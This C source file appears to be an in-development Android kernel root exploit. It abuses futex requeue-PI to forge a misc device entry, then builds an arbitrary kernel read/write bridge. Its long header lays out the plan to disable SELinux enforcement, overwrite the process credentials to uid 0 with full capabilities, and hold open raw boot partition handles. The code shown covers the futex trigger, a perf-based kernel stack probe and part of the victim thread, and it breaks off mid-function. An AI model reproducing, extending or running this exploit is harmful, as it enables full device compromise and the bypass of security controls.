/* g4_root_v221c.c — v2.21b PERSISTENT BRIDGE + CRASH-#15 HARDENING
 * (from v2.21, run-28+):
 *
 * CHANGES vs v2.21 (SESSION-LOG-20260907-RUN27 fix list, 第15崩根因):
 *   1. kread()/kwrite() TWO-SIDED TARGET WINDOW [run-28 crash #16 fix]:
 *      reject any target outside [0xFFFFFF8000000000, 0xFFFFFFFF80000000).
 *      History: run-27 crash #15 (17-hex-digit typo saturated sscanf %lx
 *      to ULONG_MAX -> pos = ULONG_MAX-(W+0x50) = ~549GB POSITIVE ->
 *      wrapped source -> usercopy BUG) called for a pos upper bound; but
 *      勘误#12 (correcting #11's math): 0x8000000000 is TEN hex digits =
 *      2^39 = 512GiB = ~549.7GB decimal — the handoff's constant was
 *      the SAME magnitude as this vector (boundary-marginal: a ~549GB
 *      pos is NOT > 512GiB), #11's "2^43/8TB" claim was itself a math
 *      error. r1's "fix" 0x4000000000 is 2^38 = 256GiB (BLOCKED
 *      this build's legitimate heal node on the linear-map heap,
 *      pos ~273GB, and would also have blocked the cred overwrite at
 *      ~438GB) — r1's false rejection aborted heal -> failure path ->
 *      exit -> crash #16. The window accepts every real kernel target
 *      observed (vmalloc/image 0xffffff80-87..., linear-map heap up to
 *      0xffffffe4-e6...) and rejects ULONG_MAX / masked-wrap /
 *      user-pointer / small values. pos<0 check kept (below-aim
 *      targets).
 *   2. kr/kw/dump handlers: hex-digit-count gate (1..16) BEFORE
 *      sscanf — the typo-length class is refused cleanly, never
 *      reaches sscanf saturation.
 *   3. kr/kw/dump STATIC->RUNTIME auto-translate: an address inside
 *      [0xffffff8008000000, 0xffffff8010000000) gets +g_slide
 *      automatically — callers may paste static VAs from IDA/kernel_sym
 *      .elf directly (dump 0xffffff8008479938 4096 just works).
 *   4. Version strings synced in ALL THREE places (勘误#7): log
 *      filename / mirror print / startup line (+readback/verdict).
 *   5. LEAK+PARK discipline on ALL post-open failure paths (crash #16
 *      root cause B): in the deferred-surgery era ANY process exit =
 *      exit_files fput of the still-forged bridge fd = flush-slot BLR
 *      panic. bridge_fail/safe_stop/safe_stop_leak now leak the fd,
 *      retire the victim, and park FOREVER — never close, never exit
 *      (v2.13-proven parked shape, 5h+ stable).
 *
 * BELOW: v2.21 PERSISTENT BRIDGE machinery verbatim (proven run-27:
 * uid0 + victim serving + 60s bridge heartbeat x4 + deferred surgery
 * ARMED). */
/* g4_root_v217.c — G4 root TWO-STAGE: misc-list bridge via RA-8 primitive
 * (run-12 G3 machinery, X70-ANALYSIS §13.23 v2.0 layout).
 *
 * v2.0 rationale (run-6 pstore): with T=W+0x50 the T.open slot landed on the
 * pi_tree stamp qword (W+0xA8 self-ref) -> misc_open blr -> IABT reboot.
 * Post-consume window (run-6 raw dump, crash-proven):
 *   W+0x90=0, W+0x98=1, W+0xA0=0 (walk-cleared waiter tree slots);
 *   W+0xA8/B0/B8, W+0xC8 = STAMP PERSIST (pi_tree + waiter->lock);
 *   W+0xC0=0 (task slot cleared), W+0xD0=120 (prio written).
 * Only T=W+0x60 puts open/release on walk-cleared qwords:
 *   T+0x60=W+0xC0 (open, cleared) / T+0x68=W+0xC8 (release = fake_lock
 *   STAMP -> NOT zero! stage-2 MUST zero it or close(bfd) IABTs).
 * Single-window layouts are unsolvable (exhaustive audit): T=0x60 forces
 * B+0x60 (binsize int) onto W+0x90 which the walk clears to 0 -> write
 * capacity gate closed. Hence TWO STAGES:
 *   stage-1 stamp = walk-valid G3 shape + bridge-minimal table;
 *   bridge open (misc_open reads ONLY fops->owner @T+0 and fops->open
 *   @T+0x60==0 -> skipped) -> fd's f_op/private_data copied into heap file;
 *   controller sets g_restage -> victim re-stamps the SAME 264B window via
 *   the SAME setsockopt (same thread/syscall/frame chain -> same dst W):
 *   W+0x48=A-8 (keep head.next->R chain intact), binsz int@W+0x90=-1,
 *   W+0x98/A8/B0/B8/C0/C8/D0=0 (poll/ioctl/compat/mmap/open/release/slot
 *   hygiene) -> full configfs read/write bridge:
 *     pread  pos = target-(W+0x50) (page == T, dual-use with F.fops @W+0x40;
 *                                   v2.9: T base moved W+0x60 -> W+0x50)
 *     pwrite pos = target-(W+0x90) (bin_buffer @W+0x88, persist-stamped)
 *   then heal, selinux, task walk, cred, close, readback.
 *
 * v2.9 (run-14 verdict, double-polluter model): the bridge open
 * SUCCEEDED (fd=133, main-open µs-coupled to the victim stage) and the
 * read fn slot + binsize verified byte-exact — but T.write@W+0x78 and
 * T.release@W+0xC8 held per-op residue: the unnamed security hook
 * behind rw_verify_area->security_file_permission (the same one the
 * run-8 discriminative experiment fingered) writes frame locals on the
 * EXECUTING op's own stack, so victim-side ops write the window
 * ("W2"). Observed read-path W2 write set {0x7A(2B), 0x94(4B), 0xC8};
 * observed clean 4/4 {W+0x70, 0x7C-0x80, 0x90-low32}. The write path's
 * frame is 0x20 deeper -> its W2 set inferred {0x5A, 0x74, 0xA8}.
 * FIX: T is a POINTER VALUE (the walk reads only F.minor/F.fops/R), so
 * relocate T W+0x60 -> W+0.50 at zero geometric cost. New T slots
 * overlap B's mutex domain, but the 4.14 fastpath touches ONLY
 * owner@+0x00: T.read@W+0x60 (mutex osq, proven-clean zone),
 * T.write@W+0x68 (mutex wait_list.next), T.open@W+0xB0,
 * T.release@W+0xB8 (stage-2-zeroed ex-pi_tree slots). kwrite carries a
 * pre-op canary (kread of 0x68/0x84/0x88/0x90 — fresh-stage µs-coupled
 * gate before every pwrite); close sentinel reads W+0xB8 and main
 * closes in the same µs window (open-protocol shape).
 *
 * v2.8 (run-13 verdict surgery, all offsets IDA-proven session ef97b55c):
 *   v2.7 moved EVERY bridge syscall victim-side and died in misc_open+0x48:
 *   the OPEN chain's own frames (SyS_openat->do_sys_open->do_filp_open->
 *   path_openat(0x143c frame)->vfs_open->do_dentry_open->chrdev_open->
 *   misc_open) descend the CALLER's stack to sp=S0-0x3F0 (run-13 pstore
 *   proof) — on the victim that swept the ENTIRE window band [408..672].
 *   open is therefore architecturally impossible victim-side (xref: no
 *   shallow direct-caller path exists — misc_open only has 2 fops data
 *   refs). close/fput chain is 0x360 deep — same class, also main-side.
 *   BUT the victim-side pread/pwrite chains measure 0x150=336 deep
 *   (sys_pread64 0x40 + vfs_read 0x20 + __vfs_read 0x90 + rw_verify_area
 *   0x20 + security_file_permission 0x40 + configfs_* 0x30 +
 *   simple_*_buffer 0x20) — BELOW the window top 408: zero window contact,
 *   so kread/kwrite STAY victim-side (f_op=T lives in the window; every
 *   op needs a template-fresh window).
 *   Second v2.7 flaw (found same session): no sched_yield before the
 *   restage. A spinning SCHED_NORMAL victim accumulates need_resched;
 *   setsockopt's EL0 return is a preemption point — schedule() ran
 *   between the stage-2 copy and the op (12-series POLLUTER mechanism
 *   restated). v2.8 loop body: sched_yield() -> restage -> op -> publish.
 *   sys_sched_yield verified pi-tail-free (call faces: _raw_spin_lock /
 *   sched_class->yield_task / blk_flush_plug_list — no rt_mutex).
 *   Open protocol: main arms SVC_RESTM, victim yield->stage2->publish,
 *   MAIN opens immediately (main's open frames land on MAIN's stack —
 *   the victim's window is untouched by them; run-11/12c/12d/12f prove
 *   main-side open walks the forge fine; their crashes were the
 *   pre-copy schedule wrecker, now closed by yield-first).
 *   Task discovery: rq->curr shortcut replaces the 16k-op init_task
 *   walk (__per_cpu_offset array + runqueues percpu VA + rq->curr@+0xB70,
 *   all cross-checked in sys_sched_yield + __schedule disasms).
 *
 * Orchestration (G3 part identical to g3_gate_v1.c v6h):
 *   victim : pin SCHED_BATCH -> GhostLock (ETIMEDOUT, dangling
 *            pi_blocked_on) -> stack probe -> build greqs1+greqs2 ->
 *            stamp #1 -> park (ZERO syscalls; the ONLY exception is the
 *            stage-2 setsockopt — identical carrier shape, lands at W).
 *   owner  : LOCK_PI(target)+LOCK_PI(chain), sleeps forever.
 *   ctrl   : KASLR slide -> GhostLock EDEADLK -> wait stamp_done ->
 *            sched_setattr(victim, NORMAL n0) = walk consume:
 *              *(A)=R  -> misc_list.head.next = R = &forge.list
 *              *(R)=A-8 -> forge.list.next = head-8 (dead link)
 *            open /dev/<node> (stat'd minor) — v2.8: MAIN-side open after
 *            a victim SVC_RESTM stage (yield->stage-2 copy->publish) ->
 *            misc_open first hop hits forge -> file->f_op = T (configfs
 *            read/write), private_data = B (=F=W+0x30). kread/kwrite via
 *            victim svc (yield->restage->pread/pwrite) -> bridge verify
 *            reads -> heal misc_list via head.prev backward walk, then:
 *            selinux enforcing byte=0, task via rq->curr shortcut
 *            (fallback init_task+0x508 comm walk), cred overwrite (uid
 *            family zero + all caps), close bridge fd (release==0
 *            verified BEFORE close), unpark victim, readback.
 *
 * STOP-LINE (read before every device run):
 *   expect: probe base hi-vmalloc; stamp -1/99; sched_setattr ret=0;
 *           bridge open ret>=0; restage_done==1; verify: read/write fn
 *           pair, W+0x90 low32=-1, W+0xC8==0.
 *   danger windows: (1) consume->head heal: NON-matching misc open walks
 *     forge.list.next=A-8 -> *(head-8)=0 -> NULL deref PANIC. ms-scale;
 *     matching opens get the fake fops (their pread/pwrite would read/
 *     write via our forged buffer — keep the window quiet). DO NOT read
 *     /proc/misc during the window.
 *     (2) bridge fd lifetime: victim must stay parked (f_op = T lives in
 *     the window). close fd BEFORE g_done.
 *     (3) restage copy: 264B memcpy transiently rewrites W+0x48 (chain
 *     next) — ns-scale, same risk class as the stamp itself; quiet env.
 *     (4) T.release == fake_lock between consume and restage: close(bfd)
 *     before a VERIFIED restage = IABT. If restage cannot be verified,
 *     LEAK the fd and exit — the exit itself will panic deterministically
 *     (fput->release); treat as NEGATIVE run, pstore, stop (§4b).
 *   timeout: 20s stamp / 10s restage / 60s park; FAILED BOOT = STOP, no
 *     second run (BootCompleteDae sysrq panic risk); panic -> pstore cat.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <netinet/in.h>
#include <linux/perf_event.h>
#include <time.h>
#include <unistd.h>
#include <dirent.h>   /* v2.21b-r6: fin op /proc scan */
#include <sys/wait.h>   /* v2.21: waitpid for the sh child */
#include <sys/wait.h>
#include <poll.h>
#include <sys/inotify.h>
#include "target_x70.h"

#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG 128
#endif
#define FUTEX_WAIT_REQUEUE_PI  11
#define FUTEX_CMP_REQUEUE_PI   12
#define FUTEX_LOCK_PI           6
#define FUTEX_UNLOCK_PI         7
#define FUTEX_WAKE              1
#define OP_PRIV(op) ((op) | FUTEX_PRIVATE_FLAG)
#define ROUTE_WAIT_SECONDS 2

#ifndef __NR_sched_setattr
#define __NR_sched_setattr 274
#endif
#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 44
#endif

#define G4_COMM_MARKER "g4rootmk"
#define G4_TASK_WALK_MAX 8192
#define G4_DEV_CANDIDATES 3
/* v2.3 (run-9 lesson): the victim's parked kernel stack is NOT frozen —
 * while it spins in userspace it is the current task on its CPU, so every
 * scheduler tick IRQ descends its entry frames straight through the
 * 408-672-byte-deep window region, re-stamping W+0x70/0x80 etc. with tick
 * frame values. run-9's verify kread hit exactly that: EINVAL (read slot
 * AND read_iter slot zero at read time) — while run-8's EPERM on mali0 was
 * the same dead-window state merely masked at the security layer (its
 * garbage read_iter slot passed the NULL check, then mali's inode got
 * denied). The window between one restage and the next tick is ~4ms while
 * a bridge op takes microseconds: RETRY the op with a fresh restage and
 * the race becomes structurally winnable. The retry doubles as the
 * discriminator: any success across retries => copy lands at W and ticks
 * were the killer; all retries exhausted => the restage copy drifted
 * W'!=W (frame-chain assumption broken). Restage pool: one socket per
 * re-stamp (fresh-socket parity with stamp#1; socket reuse unverified). */
#define G4_OP_RETRY_MAX 32
/* per-attempt restage handshake budget: victim is SCHED_BATCH and can be
 * preempted for milliseconds — 1ms would abort on mere scheduling hiccups.
 * 50ms keeps the worst case bounded (32 attempts = 1.6s/op) while the
 * typical response is microseconds. v2.8: raised to 100ms — the loop
 * body now starts with sched_yield(), which can legitimately park this
 * thread behind a competitor for a full slice before it serves. */
#define G4_OP_RETRY_BUDGET_MS 100
/* v2.8: pool 64 -> 128 (per-op restage continues; ~90 svc ops per run
 * incl. the heal backward walk) PLUS round-robin reuse as bounded
 * fallback once exhausted — the 264B copy_from_user runs at
 * do_ipv6_setsockopt entry BEFORE any group validation, so a reused
 * socket performs the identical copy at the identical frame depth and
 * the -99 reject leaves no accumulated state (run-10b died on pool
 * EXHAUSTION, not reuse; fresh sockets stay preferred, reuse wraps). */
#define G4_RESTAGE_POOL 128
#ifndef MISCDEV_OFF_MINOR
#define MISCDEV_OFF_MINOR 0x00
#endif
#ifndef major
#define major(dev) ((unsigned)(((dev) >> 8) & 0xfff) | \
                     (((unsigned)((dev) >> 32) & ~0xfff) << 12))
#define minor(dev) ((unsigned)((dev) & 0xff) | \
                     (((unsigned)((dev) >> 12) & 0xfff00) << 12))
#endif

struct x70_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t  sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_ready, waiter_waiting, owner_armed, owner_chain_done;
static atomic_int requeue_complete, waiter_wait_ok;
static atomic_int g_victim_tid, g_stamp_done, g_done, g_park_to;
static atomic_int g_ksp_ok;
/* v2.3 handshake atomics retired in v2.7 — the service loop carries its
 * own restage result in g_svc_restage. */
/* v2.3: one fresh socket per re-stamp (fresh-socket parity with stamp#1 —
 * socket reuse across a ghost-lock restamp is unverified; a per-request
 * fd keeps the retry path identical in shape to the original stamp).
 * Victim consumes the pool slot inside its own restage branch; fds are
 * closed by the victim at park exit (fd lifetime stays inside the thread
 * so the branch itself never calls close). */
static int g_restage_fds[G4_RESTAGE_POOL];
static int g_restage_fd_next;
static int g_restage_pool_ok;
/* v2.3 diagnostics: how many restages the controller requested and how
 * many handshakes failed (pool exhaustion, non-99 errno, timeout). */
static atomic_int g_restage_reqs, g_restage_fails;
static uint64_t g_slide;
static int g_cpu_victim = -1, g_cpu_ctrl = -1;

/* ---------- v2.8 service-loop channel (run-13 surgery) ----------
 * v2.7 moved every bridge syscall INTO the victim — run-13 pstore proved
 * the OPEN chain's own frames descend the CALLER's stack to sp=S0-0x3F0
 * (path_openat 0x143c frame etc.), sweeping the whole window band
 * [408..672]: victim-side open is architecturally impossible (misc_open
 * has no shallow caller; xref = 2 fops data refs only). close/fput is
 * 0x360 deep — same class. So in v2.8 the channel serves ONLY
 * pread/pwrite (chains 0x150=336 deep, below the 408 window top — zero
 * window contact, IDA session ef97b55c) plus SVC_RESTM stage-only
 * handshakes that MAIN follows up with its own open (main's open frames
 * land on MAIN's stack, the victim's window untouched by them —
 * run-11/12c/12d/12f all proved main-side open walks the forge fine;
 * their crashes were the schedule() wrecker between copy and open, which
 * the victim-side yield-first stage + immediate main open now closes).
 *
 * Loop body (victim): sched_yield() -> restage(setsockopt stage-2) ->
 * op(pread/pwrite) -> publish -> disarm. The yield clears the preemption
 * debt + starts a fresh timeslice BEFORE the copy, so schedule() cannot
 * preempt mid-body between copy and op (sys_sched_yield verified
 * pi-tail-free: call faces = _raw_spin_lock / sched_class->yield_task /
 * blk_flush_plug_list). */
#define SVC_NOP     0
#define SVC_READ    2
#define SVC_WRITE   3
#define SVC_RESTM   4   /* stage-2 copy only (pre-open freshen, heal
                         * head.next before first readback, etc.) */
/* SVC_OPEN retired in v2.8 (run-13: open chain 0x3F0 deep cannot run on
 * the victim stack); open runs on MAIN right after a SVC_RESTM publish. */
static atomic_int g_svc_req;      /* opcode while armed; 0 = idle/done */
static atomic_int g_svc_pos_lo, g_svc_pos_hi;  /* 64-bit pos split */
static atomic_int g_svc_len;
static atomic_int g_svc_res;      /* op ret as int (-1 = check errno) */
static atomic_int g_svc_errno;
static atomic_int g_svc_restage;  /* inner restage: 1 = -1/99 ok */
static unsigned char g_svc_buf[16]; /* write payload / read result */
static int g_svc_br_fd = -1;      /* bridge fd holder (process-wide fd
                                   * table; v2.8: opened by MAIN — the
                                   * victim never opens, it only uses the
                                   * fd number in pread/pwrite, which
                                   * carry no per-thread state) */
static atomic_int g_svc_served;   /* ops completed (diagnostics) */

/* controller-visible window facts (set by victim after probe) */
static atomic_int g_geo_ok;
static uint64_t g_W, g_R, g_T, g_F, g_B;
static uint32_t g_forge_minor;

/* bridge node/fd bookkeeping (declared early: the victim service loop
 * references g_bridge_node; threads share the process fd table so the
 * victim-opened fd is closeable from any thread) */
static int g_bridge_fd = -1;
/* v2.16: 通道文件预开 fd (shell 域期 open, uid0 后零路径解析 —
 * run-21b #4 杀者画像: uid0 触 /data/local/tmp open/inotify 即处决) */
static int g_cmd_fd = -1;     /* fifo mwysc.cmd read end (NONBLOCK) */
static const char *g_cmd_name = "/data/local/tmp/mwysc.cmd"; /* v2.21e fallback list */
static int g_cmd_keep = -1;   /* fifo write end held (anti-EOF) */
static int g_out_fd = -1;     /* mwysc.out write fd */
static int g_status_fd = -1;  /* /proc/self/status (heartbeat) */
static int g_ksym_fd = -1;    /* /proc/kallsyms (v2.20 pre-open) */
static int g_pstore_fd = -1;  /* pstore console-ramoops (v2.20) */
static int g_expdb_fd = -1;    /* r9: expdb raw node (sdc4) pre-opened in
                                * the SHELL domain — open() by uid0 is the
                                * kill face (runs 37/41 both died on it,
                                * by-name AND raw node). The exploit is
                                * LAUNCHED from the shell domain (adb
                                * shell), so opens before privesc run as
                                * the shell user and have never been
                                * killed. The fd survives the cred swap. */
static int g_boot_fd = -1;     /* r9: boot raw node (sdc48) same trick */
/* v2.21: persistent-bridge globals */
static uint64_t g_surg_kfile = 0;  /* armed deferred-surgery file addr (0=off) */
static uint64_t g_my_task = 0;     /* r5: our task_struct VA (set after locate;
                                    * relbl uses it instead of a comm walk —
                                    * run-32's walk-based relbl hung with the
                                    * main thread frozen at 0% CPU in S state
                                    * and zero [bridge] logs: walk removed) */
static uint64_t g_br_last_beat = 0;/* last bridge heartbeat mono_ns */
static const char *g_bridge_node = "/dev/ion";
static long futex_op(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                     uint32_t *uaddr2, uint32_t val2) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val2);
}
static uint64_t mono_ns(void) {
  struct timespec t;
  clock_gettime(CLOCK_MONOTONIC, &t);
  return (uint64_t)t.tv_sec * 1000000000ull + (uint64_t)t.tv_nsec;
}
static long perf_open(struct perf_event_attr *a, pid_t pid, int cpu,
                      int gfd, unsigned long fl) {
  return syscall(SYS_perf_event_open, a, pid, cpu, gfd, fl);
}

/* ---------- victim stack probe (v6h: IRQ reject + /dev/zero dwell) ---------- */
#define REG_SP 31
#define REG_PC 32

static int victim_probe_stack(uint64_t *out_base, uint64_t *out_spmin) {
  fprintf(stderr, "[ksp] enter tid=%u\n",
          (unsigned)atomic_load(&g_victim_tid));
  uint32_t g_victim_tid_local = (uint32_t)atomic_load(&g_victim_tid);
  uint32_t g_victim_pid_local = (uint32_t)getpid();
  struct perf_event_attr a;
  memset(&a, 0, sizeof(a));
  a.size = sizeof(a);
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 1000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
  a.sample_regs_intr = (1ULL << REG_SP) | (1ULL << REG_PC);
  a.exclude_kernel = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;

  int fd = -1;
  for (int probe_try = 1; probe_try <= 3 && fd < 0; probe_try++) {
    errno = 0;
    fd = (int)perf_open(&a, 0, -1, -1, 0);
    if (fd < 0)
      fprintf(stderr, "[ksp] open try=%d errno=%d\n", probe_try, errno);
  }
  if (fd < 0) {
    fprintf(stderr, "[ksp] open errno=%d\n", errno);
    return -1;
  }
  size_t pgsz = (size_t)sysconf(_SC_PAGESIZE);
  void *ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (ring == MAP_FAILED) {
    fprintf(stderr, "[ksp] mmap errno=%d\n", errno);
    close(fd);
    return -1;
  }
  volatile struct perf_event_mmap_page *mp = ring;
  unsigned char *base = (unsigned char *)ring + pgsz;
  uint64_t mask = 2 * pgsz - 1;
  uint64_t tail = 0;

  uint64_t cand_base = 0;
  int agree = 0, disagree = 0, samples = 0;
  int alien_ksp = 0, self_usp = 0, alien_usp = 0;
  int ksp_self = 0, ksp_self_deep = 0, ksp_self_shal = 0;
  int irq_rej = 0;
  uint64_t spmin = ~0ULL;
  int need = 1;
  struct { uint64_t tidw; int deep; uint64_t b; int n; } cen[14];
  int ncen = 0;
  int zfd = open("/dev/zero", O_RDONLY);
  static unsigned char zbuf[1 << 16];

  uint64_t probe_t0 = mono_ns();
  for (int i = 0; i < 2400 && agree < 8; i++) {
    /* run-4/5 lesson (pstore 19305 forensics): the probe MUST have a
     * wall-clock cap. Without it the loop can grind for minutes while
     * main's 30s stamp_done timeout fires first -> main gives up and
     * exits its flow while the victim keeps running; the eventual
     * stamp+consume lands with nobody to heal the head -> next misc
     * open walks the dead forge -> IABT panic (observed as 19305
     * reboot). 12s hard cap, early-out at agree>=1 (need=1). */
    if (mono_ns() - probe_t0 > 12000000000ull) {
      fprintf(stderr, "[ksp] wall-clock cap hit at iter=%d agree=%d\n",
              i, agree);
      break;
    }
    if ((i % 500) == 0)
      fprintf(stderr, "[ksp] iter=%d t=%llums agree=%d\n", i,
              (unsigned long long)((mono_ns() - probe_t0) / 1000000ull),
              agree);
    uint64_t b0 = mono_ns();
    while (mono_ns() - b0 < 400000ull)
      __asm volatile("nop");
    if (zfd >= 0) read(zfd, zbuf, sizeof(zbuf));
    struct timespec t = {0, 400000};
    nanosleep(&t, NULL);
    __sync_synchronize();
    uint64_t head = mp->data_head;
    __sync_synchronize();
    while (tail != head) {
      uint64_t off = tail & mask;
      unsigned char rec[128];
      {
        size_t first = 2 * pgsz - (size_t)off;
        if (first > 8) first = 8;
        memcpy(rec, base + off, first);
        if (8 > first) memcpy(rec + first, base, 8 - first);
      }
      struct { uint32_t type; uint16_t misc; uint16_t size; } h;
      memcpy(&h, rec, sizeof(h));
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.size > 8) {
        size_t first = 2 * pgsz - (size_t)off;
        if (first > (size_t)h.size) first = h.size;
        memcpy(rec, base + off, first);
        if ((size_t)h.size > first)
          memcpy(rec + first, base, h.size - first);
      }
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        uint64_t ip, tidw, nr, sp, pc;
        memcpy(&ip, rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&nr, rec + 24, 8);
        memcpy(&sp, rec + 32, 8);
        memcpy(&pc, rec + 40, 8);
        samples++;
        uint32_t wpid = (uint32_t)(tidw & 0xFFFFFFFF);
        uint32_t wtid = (uint32_t)(tidw >> 32);
        int is_self = (wtid == g_victim_tid_local &&
                       wpid == g_victim_pid_local);
        int is_ksp = sp >= 0xFFFFFF8000000000ULL &&
                     sp < 0xFFFFFFFFFFFF0000ULL;
        if (is_ksp) {
          uint64_t lo = sp & 0x3FFF;
          int deep = lo >= 0x3C00 && lo <= 0x3EF0;
          uint64_t b = sp & ~0x3FFFULL;
          if (is_self) ksp_self++, deep ? ksp_self_deep++ : ksp_self_shal++;
          {
            int known = 0;
            for (int j = 0; j < ncen; j++)
              if (cen[j].tidw == tidw && cen[j].deep == deep && cen[j].b == b) {
                cen[j].n++; known = 1; break;
              }
            if (!known && ncen < 14) {
              cen[ncen].tidw = tidw; cen[ncen].deep = deep;
              cen[ncen].b = b; cen[ncen].n = 1; ncen++;
            }
          }
          if ((sp & 0xFFFFFFFFULL) < 0x10000000u) { irq_rej++; continue; }
          if (!is_self) { alien_ksp++; continue; }
          if (nr == 2 && lo >= 0x80 && lo <= 0x3EF0 && deep) {
            if (!cand_base) cand_base = b;
            if (b == cand_base) { agree++; if (sp < spmin) spmin = sp; }
            else disagree++;
          }
        } else {
          if (is_self) self_usp++;
          else alien_usp++;
        }
      }
      tail += h.size;
    }
  }
  if (zfd >= 0) close(zfd);
  munmap(ring, 3 * pgsz);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  close(fd);

  fprintf(stderr,
          "[ksp] samples=%d agree=%d disagree=%d base=%#llx "
          "alien_ksp=%d self_usp=%d alien_usp=%d ksp_self=%d irq_rej=%d\n",
          samples, agree, disagree, (unsigned long long)cand_base,
          alien_ksp, self_usp, alien_usp, ksp_self, irq_rej);
  if (agree < need || disagree > 0 || !cand_base) {
    fprintf(stderr, "[ksp] stack base unresolved — abort before stamp\n");
    return -1;
  }
  if ((cand_base & 0xFFFFFFFFULL) < 0x10000000u) {
    fprintf(stderr, "[ksp] base %#llx in percpu/IRQ region — abort\n",
            (unsigned long long)cand_base);
    return -1;
  }
  *out_base = cand_base;
  *out_spmin = spmin;
  return 0;
}

/* ---------- stamp ---------- */
static void putq(unsigned char *g, int off, uint64_t v) {
  memcpy(g + off, &v, 8);
}
static void putd(unsigned char *g, int off, uint32_t v) {
  memcpy(g + off, &v, 4);
}

static void dump_greqs(const unsigned char *g, uint64_t s0) {
  fprintf(stderr, "[stamp] 264B window dump [S0-%#x, S0-%#x):\n",
          X70_GREQS_DEPTH, X70_GREQS_DEPTH - X70_GREQS_BYTES);
  for (int i = 0; i < X70_GREQS_BYTES / 8; i++) {
    uint64_t v;
    memcpy(&v, g + 8 * i, 8);
    fprintf(stderr, "  S0-%#05x  %#018llx\n",
            X70_GREQS_DEPTH - 8 * i, (unsigned long long)v);
  }
  (void)s0;
}

static void *victim_thread(void *unused) {
  (void)unused;
  int tid = (int)syscall(SYS_gettid);
  atomic_store(&g_victim_tid, tid);

  if (g_cpu_victim >= 0) {
    cpu_set_t cs;
    CPU_ZERO(&cs);
    CPU_SET(g_cpu_victim, &cs);
    if (sched_setaffinity(0, sizeof(cs), &cs))
      fprintf(stderr, "[victim] setaffinity cpu%d errno=%d (continue)\n",
              g_cpu_victim, errno);
    else
      fprintf(stderr, "[victim] pinned cpu%d\n", g_cpu_victim);
  }
  {
    struct x70_attr at;
    memset(&at, 0, sizeof(at));
    at.size = 48;
    at.sched_policy = 3 /* SCHED_BATCH */;
    at.sched_nice = 0;
    long r = syscall(SYS_sched_setattr, 0, &at, 0);
    fprintf(stderr, "[victim] SCHED_BATCH self ret=%ld errno=%d\n", r, errno);
  }

  /* 1. GhostLock */
  if (futex_op(&f_pi_chain, OP_PRIV(FUTEX_LOCK_PI), 0, NULL, NULL, 0) != 0)
    fprintf(stderr, "[victim] LOCK_PI(chain) errno=%d\n", errno);

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_armed)) { usleep(1000); }

  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  ts.tv_sec += ROUTE_WAIT_SECONDS;

  atomic_store(&waiter_waiting, 1);
  errno = 0;
  long ret = futex_op(&f_wait, OP_PRIV(FUTEX_WAIT_REQUEUE_PI), 0, &ts,
                      &f_pi_target, 0);
  atomic_store(&waiter_wait_ok, ret == 0 ? -1 : 1);
  fprintf(stderr, "[victim] WAIT_REQUEUE_PI ret=%ld errno=%d\n", ret, errno);

  int rq = 0;
  while ((rq = atomic_load(&requeue_complete)) == 0) { sched_yield(); }
  futex_op(&f_pi_chain, OP_PRIV(FUTEX_UNLOCK_PI), 0, NULL, NULL, 0);
  int oc = 0;
  while ((oc = atomic_load(&owner_chain_done)) == 0) { sched_yield(); }
  if (rq != 1 || atomic_load(&waiter_wait_ok) != 1 || oc != 1) {
    fprintf(stderr, "[victim] ghostlock gates rq=%d wait_ok=%d oc=%d — abort\n",
            rq, atomic_load(&waiter_wait_ok), oc);
    atomic_store(&g_stamp_done, 2);
    return NULL;
  }

  /* 2. stack probe (pre-stamp syscalls may hammer freely) */
  fprintf(stderr, "[victim] gates ok (rq=%d wait_ok=%d oc=%d) probe-enter\n",
          rq, atomic_load(&waiter_wait_ok), oc);
  uint64_t base = 0, spmin = 0;
  if (victim_probe_stack(&base, &spmin) < 0) {
    atomic_store(&g_ksp_ok, -1);
    atomic_store(&g_stamp_done, 2);
    return NULL;
  }
  atomic_store(&g_ksp_ok, 1);
  uint64_t S0 = base + 0x3EF0;
  uint64_t A = MISC_LIST_HEAD + g_slide;      /* misc_list.head.next slot */
  uint64_t waiter = S0 - X70_RT_WAITER_DEPTH;         /* S0-0x210 = W+0x90 */
  uint64_t W = S0 - X70_GREQS_DEPTH;                  /* W = S0-0x2A0 */
  uint64_t fake_lock = W + X70_FAKE_LOCK_GREQS;       /* W+0x00 */
  uint64_t F = W + G4_FORGE_GREQS;                    /* W+0x30 (== B) */
  uint64_t R = W + G4_R_GREQS;                        /* W+0x48 = F+0x18 */
  uint64_t T = W + G4_FOPS_GREQS;                     /* W+0x50 (v2.9) */
  uint64_t B = W + G4_FORGE_GREQS;                    /* W+0x30 (== F) */

  /* geometry asserts — abort, never guess */
  int geo_ok = 1;
  if ((S0 & 0x3FFF) != 0x3EF0) {
    fprintf(stderr, "[geo] S0&0x3FFF=%#llx != 0x3EF0 — ABORT\n",
            (unsigned long long)(S0 & 0x3FFF));
    geo_ok = 0;
  }
  if (((A - 8) & 1) != 0) {
    fprintf(stderr, "[geo] A-8 bit0 != 0 — ABORT\n");
    geo_ok = 0;
